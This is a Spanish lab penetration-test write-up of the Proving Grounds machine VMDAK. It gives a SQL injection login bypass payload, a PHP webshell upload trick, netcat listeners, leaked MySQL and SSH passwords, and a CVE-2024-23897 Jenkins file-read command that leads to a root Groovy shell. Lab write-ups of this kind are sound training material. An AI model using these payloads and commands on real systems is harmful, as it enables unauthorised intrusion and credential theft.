# Informe de Test de Intrusión — VMDAK (Proving Grounds)

Metodología: Enumeración de Infraestructura → Metodología Web

---

## 1.0 Informe de test de intrusión

### 1.1 Introducción

Este informe recoge todos los pasos necesarios para comprometer con éxito la máquina **VMDAK** de Proving Grounds (Offensive Security). Se incluye, junto a cada paso, la información de apoyo utilizada (capturas, comandos y pruebas). El documento está redactado desde el punto de vista de la **corrección y la reproducibilidad**: siguiendo estos pasos debe ser posible volver a comprometer la máquina.

### 1.2 Objetivo

El objetivo de esta evaluación es realizar un test de intrusión contra el sistema objetivo, obteniendo acceso siguiendo un enfoque metódico, desde el reconocimiento inicial hasta la obtención de las flags de usuario (`local.txt`) y de sistema (`proof.txt`).

### 1.3 Requisitos

Se requiere completar el informe incluyendo las siguientes secciones:

- Resumen general de alto nivel y recomendaciones (no técnico).
- Descripción de la metodología y de los pasos realizados.
- Cada hallazgo acompañado de capturas, comandos, código de ejemplo y el fichero de prueba (`proof` / flags).

---

## 2.0 Informe — Resumen de alto nivel

Se encargó la realización de un test de intrusión contra la máquina **VMDAK (192.168.149.103)**. El objetivo era evaluar el sistema, identificar los servicios expuestos y explotar sus fallos, reportando los hallazgos.

- **VMDAK** — Un FTP anónimo filtró un `config.xml` con la ruta del secreto inicial de Jenkins. La aplicación web del puerto 9443 era vulnerable a un **bypass de autenticación por inyección SQL** y a una **subida de ficheros insegura**, obteniendo ejecución de código como `www-data`. En el código fuente se encontraron las credenciales de MySQL; de la base de datos se extrajo la contraseña del usuario `vmdak`, con la que se accedió por **SSH** (flag de usuario). Mediante *port forwarding* se alcanzó un **Jenkins** interno vulnerable a **CVE-2024-23897** (lectura arbitraria de ficheros), con el que se leyó la contraseña de administrador. Desde la **consola Groovy** de Jenkins (que se ejecuta como root) se obtuvo una shell de **root** y la flag de sistema.

### 2.1 Informe — Recomendaciones

- **Deshabilitar el acceso anónimo al FTP** y no exponer ficheros de configuración con rutas internas.
- **Parametrizar las consultas SQL** del login para eliminar el bypass de autenticación.
- **Validar el contenido real de los ficheros subidos** (no confiar en la extensión ni en el `Content-Type`) y almacenarlos sin permisos de ejecución.
- **No almacenar credenciales en claro** en el código fuente ni en las tablas de la base de datos.
- **Actualizar Jenkins** a una versión que corrija **CVE-2024-23897** (≥ 2.442 / LTS 2.426.3) y no ejecutar el servicio como root.
- Restringir el acceso a la **consola de scripts** de Jenkins.

---

## 3.0 Informe — Metodologías

### 3.1 Informe — Recopilación de información

La dirección IP concreta del objetivo fue:

**Red del laboratorio**
```
192.168.149.103
```

IP de la máquina atacante (túnel VPN): `192.168.45.187`

### 3.2 Informe — Enumeración de servicios

Escaneo completo de puertos con Nmap:

```bash
nmap -p- --open -T4 192.168.149.103
```

![](<imagenes/vmdak_01_nmap_full.png>)

Escaneo de versiones y scripts sobre los puertos abiertos:

```bash
nmap -p 21,22,80,9443 -sCV 192.168.149.103
```

![](<imagenes/vmdak_02_nmap_sv.png>)

| Dirección IP del servidor | Puertos abiertos | Servicio / Banner |
|---------------------------|------------------|-------------------|
| 192.168.149.103 | TCP: 21 | FTP — vsftpd 3.0.3 (login anónimo permitido) |
| 192.168.149.103 | TCP: 22 | SSH — OpenSSH 8.2p1 |
| 192.168.149.103 | TCP: 80 | HTTP — Apache 2.4.41 (403 Forbidden) |
| 192.168.149.103 | TCP: 9443 | HTTPS — Apache 2.4.41 (Employee Management System) |

El FTP permite *login anónimo* y contiene un fichero `config.xml` con información de **Jenkins**, incluida la ruta del secreto inicial (`/root/.jenkins/secrets/initialAdminPassword`):

```bash
ftp anonymous@192.168.149.103
```

![](<imagenes/vmdak_03_ftp_config.png>)

### 3.3 Informe — Explotación (Penetration)

**Vulnerabilidad explotada:** Bypass de autenticación por SQLi + subida de ficheros insegura → RCE
**Sistema vulnerable:** 192.168.149.103 (puerto 9443)
**Explicación de la vulnerabilidad:** el formulario de login concatena la entrada del usuario en la consulta SQL, permitiendo autenticarse como administrador con una inyección booleana. Una vez dentro, la función de subida de "imagen" filtra únicamente por el tipo declarado, evadible interceptando la petición, lo que permite subir una *webshell* PHP y ejecutar comandos.
**Corrección de la vulnerabilidad:** usar consultas parametrizadas y validar el contenido real de las subidas.
**Severidad:** Crítica

**Recopilación de información:**

El único puerto web accesible es el 9443, que presenta un panel de login (Employee Management System):

![](<imagenes/vmdak_04_login9443.png>)

El login es vulnerable a **inyección SQL**. Interceptando la petición con Burp e inyectando `admin' or '1'='1'-- -` en el usuario, se inicia sesión como **administrador**:

![](<imagenes/vmdak_05_sqli_bypass.png>)

Desde la consola de administración se pueden crear y editar usuarios. Una de las funciones permite **cargar una imagen** de perfil:

![](<imagenes/vmdak_06_admin_console.png>)

Se intercepta la subida con **Burp** y se sube una *webshell* PHP cambiando la extensión a `.php` y manteniendo `Content-Type: image/png`, evadiendo el filtro:

![](<imagenes/vmdak_07_upload_burp.png>)

Al invocar la *webshell* con un *listener* a la escucha se obtiene una shell como **`www-data`**:

```bash
nc -lvnp 4444
```

![](<imagenes/vmdak_08_revshell_www.png>)

En `/var/www` se encuentra el repositorio `prison`, cuyo código fuente contiene las **credenciales de MySQL**:

![](<imagenes/vmdak_09_prison_creds.png>)

Conectando a MySQL, en la base de datos `employee_akpoly` la tabla `tblleave` contiene la contraseña del usuario `vmdak`:

```bash
mysql -u root -psqlCr3ds3xp0seD
```

![](<imagenes/vmdak_10_mysql.png>)

Se confirma la existencia del usuario `vmdak` en el sistema:

![](<imagenes/vmdak_11_passwd.png>)

Credenciales obtenidas:

```
MySQL root : sqlCr3ds3xp0seD
Base de datos : employee_akpoly
Usuario vmdak (SSH) : RonnyCache001
```

Se accede por **SSH** como `vmdak` con esa contraseña y se obtiene la **flag de usuario** (`local.txt`):

```bash
ssh vmdak@192.168.149.103
```

![](<imagenes/vmdak_12_ssh_userflag.png>)

**Prueba (flag de usuario):**

```
local.txt → f76f00bca48f20293872c3db749a87f4
```

**Escalada de privilegios**

**Vulnerabilidad explotada:** Jenkins interno (CVE-2024-23897, lectura arbitraria de ficheros) + consola Groovy ejecutada como root
**Sistema vulnerable:** 192.168.149.103 (servicio Jenkins en 127.0.0.1:8080)
**Explicación de la vulnerabilidad:** Jenkins escucha solo en `localhost`. Su CLI, en la versión instalada, interpreta un argumento con prefijo `@` como una ruta de fichero y filtra su contenido en los mensajes de error (**CVE-2024-23897**), lo que permite leer `initialAdminPassword`. La consola de scripts de Jenkins ejecuta código Groovy con los privilegios del servicio, que corre como **root**.
**Corrección de la vulnerabilidad:** actualizar Jenkins, no ejecutarlo como root y restringir la consola de scripts.
**Severidad:** Crítica

Con `ss -tlnp` se observa un servicio en `127.0.0.1:8080` (Jenkins) inaccesible desde el exterior. Se crea un **reenvío de puertos** por SSH para redirigir ese 8080 al 7080 local:

```bash
ss -tlnp
ssh -N -L 7080:127.0.0.1:8080 vmdak@192.168.149.103
```

![](<imagenes/vmdak_13_portforward.png>)

Accediendo a `http://127.0.0.1:7080` se confirma un **Jenkins** (versión vulnerable), que solicita la credencial de administrador cuya ruta ya conocíamos por el FTP:

![](<imagenes/vmdak_14_jenkins.png>)

Siguiendo la documentación de **CVE-2024-23897**, se descarga `jenkins-cli.jar` y se lee `initialAdminPassword`, obteniendo la contraseña de administrador:

```bash
wget http://127.0.0.1:7080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -s http://127.0.0.1:7080/ who-am-i "@//root/.jenkins/secrets/initialAdminPassword"
```

![](<imagenes/vmdak_15_cve_fileread.png>)

Se inicia sesión como **Admin** y se accede a la **consola de scripts** (Groovy) de Jenkins:

![](<imagenes/vmdak_16_script_console.png>)

Como Groovy es el lenguaje de scripting de Jenkins, se ejecuta una **reverse shell**. Al recibir la conexión se obtiene una shell como **root**:

```bash
nc -lvnp 9001
```

![](<imagenes/vmdak_17_groovy_revshell.png>)

Se confirma el acceso como root y se obtiene la **flag de sistema** (`proof.txt`):

![](<imagenes/vmdak_18_root_flag.png>)

**Prueba (flag de sistema):**

```
proof.txt → b655facc619bdcca668e911204ba98df
```

### 3.4 Informe — Limpieza (House Cleaning)

Tras completar los objetivos, se eliminaron de la máquina los artefactos introducidos durante la prueba: la *webshell* PHP subida al panel, el fichero `jenkins-cli.jar` descargado y cualquier fichero temporal utilizado. Se cerraron las sesiones y el túnel SSH de *port forwarding*, dejando el sistema en su estado original.
